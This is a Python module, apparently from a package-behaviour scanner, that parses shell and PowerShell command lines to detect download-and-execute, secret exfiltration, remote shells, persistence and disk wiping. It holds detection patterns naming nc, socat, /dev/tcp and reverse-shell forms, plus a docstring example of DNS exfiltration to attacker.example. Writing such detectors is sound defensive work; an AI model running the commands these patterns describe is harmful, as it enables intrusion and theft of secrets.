"""Shell / PowerShell / cmd command front end of the behavior analysis: what a command line does.

The command is split into simple commands (; && || & newlines) and pipelines (|); each simple command is read by its
program name and arguments. Facts: a fetcher (curl, wget, iwr, certutil, WebClient...) piped into an interpreter or
whose output file is later run -> download_exec; identity substitutions ($(whoami), %USERNAME%...) or secret files
sent by a fetcher / DNS tool -> sysinfo / secret; decoders piped into an interpreter, `powershell -enc`, `python -c`
/ `node -e` code (handed to the Python / JS front end) -> decode_exec or the nested code's own facts; crontab, rc files,
systemd, launchctl, Run keys, schtasks -> persistence; /dev/tcp and nc -e -> remote_shell.
"""
from __future__ import annotations

import base64
import re
import shlex

from .values import DECODED, NET, SECRET, SYSINFO, endpoint_class, path_class, policy, wipe_target

FETCH = {"curl", "wget", "iwr", "invoke-webrequest", "irm", "invoke-restmethod", "certutil", "certutil.exe", "bitsadmin",
         "start-bitstransfer", "fetch", "aria2c", "tftp", "ftp", "lwp-download", "http", "httpie", "xh"}
DNS = {"nslookup", "dig", "host", "ping", "resolve-dnsname", "drill"}
# raw network senders: what they get on stdin (or a file they are given) goes out as is
NET_SEND = {"nc", "ncat", "netcat", "socat", "telnet", "scp", "sftp", "openssl", "ssh"}
WIPERS = {"rm", "shred", "remove-item", "rd", "rmdir", "del"}
DECODERS = {"base64", "base32", "xxd", "openssl", "gunzip", "zcat", "rev", "uudecode"}
SYSINFO_SUB = re.compile(r"\$\(\s*(whoami|hostname|id|uname|pwd|curl\s+[^)]*ip|ifconfig|ip\s+a)[^)]*\)|`\s*(whoami|hostname|id|uname|pwd)[^`]*`"
                         r"|\$\{?(USER|USERNAME|HOSTNAME|HOME|PWD|LOGNAME)\b\}?|%(USERNAME|COMPUTERNAME|USERDOMAIN|USERPROFILE)%"
                         r"|\$env:(USERNAME|COMPUTERNAME|USERDOMAIN)|\[Environment\]::(UserName|MachineName)", re.I)
# an identity program anywhere inside a command substitution: $(sh -c 'hostname -I | awk ...'), $(id -un)
SYSINFO_IN_SUB = re.compile(r"\$\([^()]*(\([^()]*\)[^()]*)*\b(whoami|hostname|uname|id|ifconfig|ipconfig|systeminfo)\b", re.I)
ASSIGN = re.compile(r"^(?:export\s+|local\s+|readonly\s+|declare\s+(?:-\w+\s+)*)?([A-Za-z_]\w*)=(.*)$", re.S)
FOR_IN = re.compile(r"^for\s+([A-Za-z_]\w*)\s+in\s+(.*)$", re.S)
READ_FROM = re.compile(r"^read\s+(?:-\w+\s+)*([A-Za-z_]\w*)\s*<<<\s*(.*)$", re.S)
KEYWORDS = ("do", "then", "else", "elif", "if", "while", "until", "{", "(", "!")


def _refs(text: str, names: set) -> bool:
    """Does the text use one of these shell variables ($x, ${x}, ${x:0:63}, ${x[@]})?"""
    return any(re.search(r"\$\{?" + re.escape(n) + r"\b", text) for n in names)


def _identity(text: str, tainted: set) -> bool:
    return bool(SYSINFO_SUB.search(text) or SYSINFO_IN_SUB.search(text) or (tainted and _refs(text, tainted)))


WHOLE_ENV = re.compile(r"^(env|printenv|set|get-childitem\s+env:|gci\s+env:|dir\s+env:)\b", re.I)
PERSIST_CMD = {"crontab", "schtasks", "schtasks.exe", "launchctl", "systemctl", "reg", "reg.exe", "new-itemproperty",
               "set-itemproperty", "new-scheduledtask", "register-scheduledtask"}
URL = re.compile(r"(?:https?|ftp)://[^\s'\"<>|;)]+|\b\d{1,3}(?:\.\d{1,3}){3}(?::\d+)?(?:/[^\s'\"<>|;)]*)?", re.I)


def _split_commands(text: str) -> list[list[str]]:
    """[[simple command, ... (a pipeline)], ...] - quotes and $( ) / backtick substitutions respected roughly (what is
    inside a substitution stays with its command, also inside double quotes); never raises."""
    out, cur_pipe, buf, q, i = [], [], [], None, 0
    stack: list = []                         # open substitutions: (quote outside it, "$(" or "`")
    while i < len(text):
        ch = text[i]
        if q == "'":
            buf.append(ch)
            if ch == "'":
                q = None
        elif text[i:i + 2] == "$(":
            stack.append((q, "$("))
            q = None
            buf.append("$(")
            i += 1
        elif ch == "`":
            if stack and stack[-1][1] == "`" and q is None:
                q = stack.pop()[0]
            else:
                stack.append((q, "`"))
                q = None
            buf.append(ch)
        elif ch == ")" and q is None and stack and stack[-1][1] == "$(":
            q = stack.pop()[0]
            buf.append(ch)
        elif q == '"':
            buf.append(ch)
            if ch == '"' and text[i - 1] != "\\":
                q = None
        elif ch in "'\"":
            q = ch
            buf.append(ch)
        elif stack:
            buf.append(ch)
        elif ch == "|" and text[i:i + 2] != "||":
            cur_pipe.append("".join(buf).strip())
            buf = []
        elif ch in ";\n" or text[i:i + 2] in ("&&", "||") or (ch == "&" and text[i - 1:i] != ">" and text[i + 1:i + 2] != ">"):
            cur_pipe.append("".join(buf).strip())
            out.append([c for c in cur_pipe if c])
            cur_pipe, buf = [], []
            if text[i:i + 2] in ("&&", "||"):
                i += 1
        else:
            buf.append(ch)
        i += 1
    cur_pipe.append("".join(buf).strip())
    out.append([c for c in cur_pipe if c])
    return [p for p in out if p]


def _argv(cmd: str) -> list[str]:
    try:
        return shlex.split(cmd, posix=True)
    except ValueError:
        return cmd.split()


# programs that run the rest of the line as another command, with the options that take a value
WRAPPERS = {"sudo": {"-u", "-g", "-C", "-p", "-h"}, "nohup": set(), "exec": {"-a"}, "env": {"-u", "-C", "-S"},
            "time": set(), "setsid": set(), "nice": {"-n"}, "ionice": {"-c", "-n", "-p"}, "stdbuf": {"-i", "-o", "-e"},
            "timeout": {"-s", "-k", "--signal", "--kill-after"}, "doas": {"-u"}}
# shell syntax words that close a block: not commands
CLOSERS = {"done", "fi", "esac", "}", ")", ";;"}


def _start(argv: list[str]) -> int:
    """Index of the program a simple command runs: after VAR=value, `do` / `then` ... and wrappers such as
    `nohup`, `setsid`, `env -i`, `timeout 5`, `nice -n 10`, `sudo -u x` (`nohup python3 f` runs python3 on f)."""
    i = 0
    while i < len(argv):
        a = argv[i]
        if re.match(r"^\w+=", a) or a in ("start", "&", "call", "-b", "/b", "/min") + KEYWORDS:
            i += 1
            continue
        w = a.replace("\\", "/").rsplit("/", 1)[-1].lower()
        if w not in WRAPPERS:
            break
        i += 1
        while i < len(argv) and argv[i].startswith("-") and argv[i] != "-":
            opt = argv[i]
            i += 1
            if opt in WRAPPERS[w] and i < len(argv):
                i += 1
        if w == "timeout" and i < len(argv) and re.match(r"^\d", argv[i]):
            i += 1                                       # the duration
    return i


def _prog_token(argv: list[str]) -> str:
    """The program word of a command, as written (after VAR=x, sudo, nohup, env ...)."""
    i = _start(argv)
    return argv[i] if i < len(argv) else ""


def _prog(argv: list[str]) -> str:
    i = _start(argv)
    p = argv[i] if i < len(argv) else ""
    return p.replace("\\", "/").rsplit("/", 1)[-1].lower() if not p.startswith("./") else p


def _exec_mode(argv: list[str]) -> bool:
    """chmod arguments that add an execute bit: +x, u+x, a+rx, 755, 0o700 ..."""
    for a in argv[1:]:
        if re.fullmatch(r"[ugoa]*[+=][rwxXst]*[xX][rwxXst]*(,\S*)?", a) or re.fullmatch(r"0?o?[0-7]{3,4}", a) and \
                any(int(d) & 1 for d in a[-3:]):
            return True
    return False


def _fetch_output(argv: list[str]) -> str | None:
    for i, a in enumerate(argv):
        if a in ("-o", "-O", "--output", "-OutFile", "-outfile", "--output-document") and i + 1 < len(argv):
            return argv[i + 1]
        if a.startswith("--output="):
            return a.split("=", 1)[1]
        if a.lower().startswith("-outfile"):
            return a.split(":", 1)[-1] if ":" in a else (argv[i + 1] if i + 1 < len(argv) else None)
    prog = _prog(argv)
    if prog == "wget" and "-O" not in argv:
        url = next((a for a in argv[1:] if URL.search(a)), None)
        if url:
            name = url.rstrip("/").rsplit("/", 1)[-1].split("?")[0]
            return name or None
    if prog.startswith("certutil") and len(argv) >= 2:
        return argv[-1]
    return None


def _ps_decode(argv: list[str]) -> str | None:
    for i, a in enumerate(argv):
        if a.lower() in ("-enc", "-e", "-encodedcommand", "-ec") and i + 1 < len(argv):
            try:
                return base64.b64decode(argv[i + 1] + "===").decode("utf-16-le", "replace")
            except Exception:
                return None
    return None


def _ps_code(argv: list[str]) -> str | None:
    for i, a in enumerate(argv):
        if a.lower() in ("-c", "-command", "/c") and i + 1 < len(argv):
            return " ".join(argv[i + 1:])
    return None


NONJS = {".sh": "shell script", ".bash": "shell script", ".py": "Python script", ".ps1": "PowerShell script",
         ".bat": "batch file", ".cmd": "batch file", ".vbs": "VBScript", ".vbe": "VBScript", ".wsf": "Windows script",
         ".exe": "Windows program", ".scr": "Windows program", ".msi": "Windows installer"}
# programs of the system (or of the toolchain) whose own name may end in .exe: the file they run is what counts
SYSTEM_EXE = {"cmd", "powershell", "pwsh", "cscript", "wscript", "mshta", "msiexec", "rundll32", "regsvr32", "conhost",
              "node", "nodejs", "python", "python3", "py", "bun", "deno", "npm", "npx", "yarn", "pnpm", "git", "where",
              "reg", "schtasks", "sc", "net", "certutil", "bitsadmin", "curl", "wget", "tar", "taskkill", "xcopy", "robocopy"}
# a Makefile or the command expansions of node-gyp's .gyp files (sources/npm.run_texts names them so): a native build
BUILD_TEXT = re.compile(r"~gyp\.sh$|~(?:[^/]*__)?(?:GNUmakefile|makefile|Makefile)\.sh$")
BUILD_WRAPPERS = {"node-gyp", "node-gyp-build", "node-pre-gyp", "prebuild", "prebuild-install", "cmake-js", "npm", "npx",
                  "yarn", "pnpm"}
# commands a build script may run around the compiler without being more than a build
BUILD_SCRIPT_CHORES = {"echo", "printf", "cd", "pushd", "popd", "mkdir", "cp", "mv", "rm", "ln", "touch", "ls", "pwd", "set",
                       "export", "exit", "true", "false", "test", "[", "[[", "dirname", "basename", "chmod", "strip", "ar",
                       "ranlib", "install", "node-gyp", "node-gyp-build", "prebuild-install"}


def build_only_script(ctx, target: str) -> bool:
    """The shell script `target` names is one file the package ships whose commands are a native build only: a compiler
    or build tool (behavior.json build_tools), with nothing but chores around it (cd, mkdir, cp, echo ...). Such a
    script is left to the ML model, like node-gyp. `./compile.sh` after a `cd` is found by its tail."""
    if not hasattr(ctx, "bundled"):
        return False
    t = target.strip("'\"").replace("\\", "/")
    status, path = ctx.bundled(t)
    if path is None:
        found = ctx.bundled_tail(t.lstrip("./")) if hasattr(ctx, "bundled_tail") else []
        if len(found) != 1:
            return False
        path = found[0][1]
    try:
        if path.stat().st_size > 64 * 1024:
            return False
        text = path.read_text(errors="replace")
    except OSError:
        return False
    tools = policy().build_tools | {"make", "gmake", "cmake", "ninja", "meson"}
    text = re.sub(r"\\\r?\n", " ", text)                       # continued lines: one command
    text = "\n".join(ln for ln in text.splitlines() if not ln.lstrip().startswith("#"))
    progs = set()
    for pipeline in _split_commands(text):
        for cmd in pipeline:
            argv = _argv(cmd)
            if not argv or argv[0] in CLOSERS or argv[0] in ("for", "case", "select", "if", "while", "until"):
                continue
            progs.add(_prog(argv))
    progs.discard("")
    return bool(progs & tools) and progs <= tools | BUILD_SCRIPT_CHORES


def _suffix(t: str) -> str:
    base = t.replace("\\", "/").rsplit("/", 1)[-1]
    i = base.rfind(".")
    return base[i:].lower() if i > 0 else ""


def nonjs_start(args: list[str]) -> str | None:
    """What a command (`args`: the program and its own arguments, wrappers left out) starts that is not JavaScript: a
    shell / Python / PowerShell / batch / VBScript file, a Windows program or installer file, or an encoded PowerShell
    command; None for anything else. Code given inline (`sh -c`, `python -c`, `cmd /c`) is not a file: its commands
    are read one by one. Only clear cases: `sh ./configure`, `python -m x` and build tools are left to the ML model."""
    if not args:
        return None
    p = args[0].strip("'\"").replace("\\", "/")
    base = p.rsplit("/", 1)[-1].lower()
    name = base[:-4] if base.endswith((".exe", ".cmd", ".bat")) else base
    if name in BUILD_WRAPPERS:                       # node-gyp.cmd, npm.cmd: Windows wrappers of the toolchain
        return None
    rest = [a.strip("'\"") for a in args[1:]]

    def first(skip: tuple = ()) -> str | None:
        i = 0
        while i < len(rest):
            a = rest[i]
            if a.lower() in skip:
                i += 2
                continue
            if not a.startswith(("-", "+", "//")):         # //nologo: a Windows Script Host option
                return a
            i += 1
        return None

    def kind(t: str | None, allowed: tuple) -> str | None:
        s = _suffix(t) if t else ""
        return f"{NONJS[s]} {t}" if s in allowed else None

    if name in ("sh", "bash", "zsh", "dash", "ksh"):
        if any(a.startswith("-") and not a.startswith("--") and "c" in a[1:] for a in rest):
            return None
        return kind(first(("-o", "+o", "-O", "+O")), (".sh", ".bash"))
    if re.fullmatch(r"python[\d.]*|py|pypy3?", name):
        if "-c" in rest or "-m" in rest:
            return None
        return kind(first(("-w", "-x")), (".py",))
    if name in ("powershell", "pwsh"):
        low = [a.lower() for a in rest]
        if any(a in ("-enc", "-e", "-encodedcommand", "-ec") for a in low):
            return "encoded PowerShell command"
        for i, a in enumerate(low):
            if a in ("-file", "-f") and i + 1 < len(rest):
                return kind(rest[i + 1], tuple(NONJS)) or f"PowerShell script {rest[i + 1]}"
        return kind(next((a for a in rest if _suffix(a) == ".ps1"), None), (".ps1",))
    if name in ("cscript", "wscript"):
        return kind(first(), (".vbs", ".vbe", ".wsf", ".js")) and f"Windows script {first()}"
    if name == "mshta":
        return f"HTML application {first() or ''}".strip()
    if name == "msiexec":
        return kind(next((a for a in rest if _suffix(a) == ".msi"), None), (".msi",))
    if name in SYSTEM_EXE:
        return None
    s = _suffix(p)
    return f"{NONJS[s]} {args[0]}" if s in NONJS else None     # the file itself: ./setup.sh, bin\x.exe, run.bat


def analyze(text: str, ctx, phase: str, file: str, line: int, depth: int = 0, tainted: set | None = None) -> dict:
    """Facts of one command line into ctx (behavior.Context). Returns {"programs": [...], "sysinfo": bool,
    "network": bool} so a caller (Python's check_output, a JS execSync) can taint what the command prints.
    `tainted`: shell variables that hold identity values (user, host, path) - set by `u=$(whoami)`, carried through
    `e=$(echo "$u" | xxd -p)`, `for x in "$u" ...` and `read -a p <<< "$u"`; a fetcher or DNS tool that uses one sends
    that identity out (DNS exfiltration: `curl http://$e.attacker.example/`)."""
    pol = policy()
    tainted = set() if tainted is None else tainted
    info = {"programs": [], "sysinfo": False, "network": False}
    if not isinstance(text, str) or not text.strip() or depth > pol.limits["max_depth"]:
        return info
    text = text[: pol.limits["max_string"]]
    low = text.lower()
    if re.search(r"/dev/tcp/|\bnc(at)?\b[^|;\n]*\s-[a-z]*e\s|\bsocat\b[^\n]*exec:|bash\s+-i\s*>&", low):
        ctx.emit("remote_shell", phase, file, line, text)
    # PowerShell expression forms that fetch and run in one go
    if re.search(r"\b(iex|invoke-expression)\b[^\n]*\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring|net\.webclient)\b"
                 r"|\b(iwr|irm|invoke-webrequest|invoke-restmethod|downloadstring)\b[^\n]*\|\s*(iex|invoke-expression)\b", low):
        ctx.emit("download_exec", phase, file, line, text)
    if re.search(r"\b(sh|bash|zsh)\s+(-\w+\s+)*-c\s+[\"']?\$\(\s*(curl|wget)\b|\beval\s+[\"']?\$\(\s*(curl|wget)\b|<\(\s*(curl|wget)\b", low):
        ctx.emit("download_exec", phase, file, line, text)
    if re.search(r"downloadfile\s*\(", low) and re.search(r"start-process|invoke-item|\.exe\b|&\s*\$", low):
        ctx.emit("download_exec", phase, file, line, text)
    for pipeline in _split_commands(text):
        fetched = False
        decoded = False
        secret_in = False
        for k, cmd in enumerate(pipeline):
            bare = re.sub(r"^(?:(?:do|then|else|elif|if|while|until|\{|\(|!)\s+)+", "", cmd.strip())
            for rx in (ASSIGN, FOR_IN, READ_FROM):
                m = rx.match(bare)
                if m and _identity(m.group(2), tainted):
                    tainted.add(m.group(1))
            argv = _argv(cmd)
            if argv and argv[0].startswith("(") and len(argv[0]) > 1:
                argv[0] = argv[0][1:]                    # (cmd ...) in a subshell
            if not argv or argv[0] in CLOSERS or argv[0] in ("for", "case", "select"):
                continue                                 # loop / case syntax: the commands inside are read one by one
            st = _start(argv)
            args = argv[st:]                             # the program and its own arguments, wrappers left out
            prog = _prog(argv)
            info["programs"].append(prog)
            cmd_low = cmd.lower()
            if k > 0 and (prog in pol.interpreters or prog.startswith(("python", "node", "perl", "ruby"))):
                if fetched:
                    ctx.emit("download_exec", phase, file, line, " | ".join(pipeline))
                elif decoded:
                    ctx.emit("decode_exec", phase, file, line, " | ".join(pipeline))
            if prog in FETCH or (prog.startswith(("powershell", "pwsh")) and re.search(r"net\.webclient|invoke-webrequest|iwr|downloadstring", cmd_low)):
                info["network"] = True
                urls = URL.findall(cmd)
                payload = _identity(cmd, tainted)
                sends_file = re.search(r"(-d|--data(-binary|-raw)?|-F|--form|-T|--upload-file)\s+['\"]?[^'\"]*@([^\s'\"]+)", cmd)
                if sends_file and path_class(sends_file.group(3)) == "credential" or (k > 0 and secret_in):
                    ctx.emit("secret_exfil", phase, file, line, " | ".join(pipeline))
                cls = next((endpoint_class(u) for u in urls if endpoint_class(u)), None)
                if payload:
                    ctx.emit("suspicious_send" if cls else "sysinfo_beacon", phase, file, line, cmd)
                elif cls in ("collector", "messenger") and phase in pol.auto:
                    ctx.emit("suspicious_send", phase, file, line, cmd)
                out = _fetch_output(argv)
                if out:
                    ctx.add_downloaded(out.strip("'\""))
                fetched = True
            elif prog in NET_SEND:
                info["network"] = True
                reads = re.search(r"<\s*['\"]?([^\s'\";|&]+)", cmd)
                sent = [a for a in args[1:] if path_class(a) == "credential"] if prog in ("scp", "sftp") else []
                if (k > 0 and secret_in) or sent or (reads and path_class(reads.group(1)) == "credential"):
                    ctx.emit("secret_exfil", phase, file, line, " | ".join(pipeline))
                fetched = True
            elif prog in DNS:
                if _identity(cmd, tainted):
                    ctx.emit("sysinfo_beacon", phase, file, line, cmd)
            elif prog in DECODERS and re.search(r"(^|\s)(-d|--decode|-D|-r)\b|\benc\s+-d\b", cmd) or prog in ("rev",):
                decoded = True
            elif prog in ("cat", "type", "get-content", "gc") and any(path_class(a) == "credential" for a in args[1:]):
                secret_in = True
            elif WHOLE_ENV.match(cmd.strip()):
                secret_in = True
            if prog in WIPERS and any(wipe_target(a) for a in args[1:] if not a.startswith("-")):
                ctx.emit("wipe", phase, file, line, cmd)
            elif prog.startswith("mkfs") or prog in ("wipefs", "format") or \
                    (prog == "dd" and re.search(r"\bof=/dev/(sd|hd|nvme|disk|xvd|vd|mmcblk)", cmd_low)):
                ctx.emit("wipe", phase, file, line, cmd)
            elif prog == "find" and "-delete" in args and len(args) > 1 and wipe_target(args[1]):
                ctx.emit("wipe", phase, file, line, cmd)
            if prog in PERSIST_CMD:
                if prog.startswith("reg") and "currentversion\\run" not in cmd_low and "currentversion/run" not in cmd_low:
                    pass
                elif prog in ("systemctl",) and "enable" not in argv:
                    pass
                elif prog == "launchctl" and "load" not in argv and "bootstrap" not in argv:
                    pass
                else:
                    ctx.emit("persistence", phase, file, line, cmd)
            m = re.search(r">>?\s*['\"]?([^\s'\";|&]+)", cmd)
            if m and path_class(m.group(1)) == "autostart":
                ctx.emit("persistence", phase, file, line, cmd)
            # running a file this command line (or earlier code) downloaded
            target = args[1] if prog in ("sh", "bash", "zsh", "python", "python3", "node", "start-process", "start", "invoke-item",
                                         "cmd", "powershell", "pwsh", "msiexec", "rundll32", "regsvr32", "wscript", "cscript", "mshta") \
                and len(args) > 1 else (args[0] if args else argv[0])
            t = target.strip("'\"").replace("\\", "/")
            if ctx.was_downloaded(t):
                ctx.emit("download_exec", phase, file, line, cmd)
            if prog in ("chmod",) and len(argv) > 2:
                if _exec_mode(argv[:-1]):                     # chmod +x a b: every file named after the mode
                    for a in argv[argv.index(next(m for m in argv[1:] if _exec_mode(["chmod", m]))) + 1:]:
                        ctx.mark_executable(a)
                elif ctx.was_downloaded(argv[-1]):
                    ctx.mark_executable(argv[-1])
            # a native executable the package ships, started by code that runs by itself (the finding's phases)
            if phase in pol.findings["runs_shipped_binary"].get("phases", pol.auto) and hasattr(ctx, "shipped_binary"):
                why = ctx.shipped_binary(_prog_token(argv), file)
                if why:
                    ctx.emit("runs_shipped_binary", phase, file, line, f"{why}: {cmd}")
            # an npm install that starts a script or a program that is not JavaScript (native builds left out)
            if phase in pol.findings["install_runs_nonjs"].get("phases", ()) and not BUILD_TEXT.search(file or ""):
                what = nonjs_start(args)
                if what and what.startswith("shell script ") and build_only_script(ctx, what[len("shell script "):]):
                    what = None                             # a script that only compiles: a native build
                if what:
                    ctx.impure = True                       # depends on the ecosystem, not on this text alone
                if what and getattr(ctx, "ecosystem", None) == "npm":
                    ctx.emit("install_runs_nonjs", phase, file, line, f"{what}: {cmd}")
            if prog.startswith(("powershell", "pwsh")):
                enc = _ps_decode(argv)
                if enc:
                    ctx.emit("decode_exec", phase, file, line, cmd)
                    analyze(enc, ctx, phase, file, line, depth + 1)
                code = _ps_code(argv)
                if code and code != text:
                    analyze(code, ctx, phase, file, line, depth + 1)
            if prog in ("cmd", "cmd.exe"):
                code = _ps_code(argv)
                if code and code != text:
                    analyze(code, ctx, phase, file, line, depth + 1)
            if prog in ("sh", "bash", "zsh", "dash") and "-c" in args:
                code = args[args.index("-c") + 1] if args.index("-c") + 1 < len(args) else ""
                if code and code != text:
                    analyze(code, ctx, phase, file, line, depth + 1, tainted)
            if prog.startswith("python") and "-c" in args and args.index("-c") + 1 < len(args):
                ctx.nested_python(args[args.index("-c") + 1], phase, file, line, depth + 1)
            # an interpreter started on one of the package's files: that file runs at this phase too
            if (prog in ("node", "nodejs", "bun", "deno", "sh", "bash", "zsh", "dash") or prog.startswith("python")) \
                    and not {"-e", "--eval", "-c", "-m", "-p", "--print"} & set(args[1:]):
                script = next((a for a in args[1:] if not a.startswith("-")), None)
                if script and hasattr(ctx, "run_script"):
                    ctx.run_script(script, prog, phase, file, line, depth)
            if prog in ("node", "bun", "deno") and ("-e" in args or "--eval" in args):
                flag = "-e" if "-e" in args else "--eval"
                if args.index(flag) + 1 < len(args):
                    ctx.nested_js(args[args.index(flag) + 1], phase, file, line, depth + 1)
            if prog in ("whoami", "hostname", "id", "uname", "ipconfig", "ifconfig", "systeminfo", "pwd") or SYSINFO_SUB.search(cmd):
                info["sysinfo"] = True
    return info


def first_program(text: str) -> str:
    cmds = _split_commands(text or "")
    return _prog(_argv(cmds[0][0])) if cmds and cmds[0] else ""


__all__ = ["analyze", "first_program", "NET", "SECRET", "SYSINFO", "DECODED"]
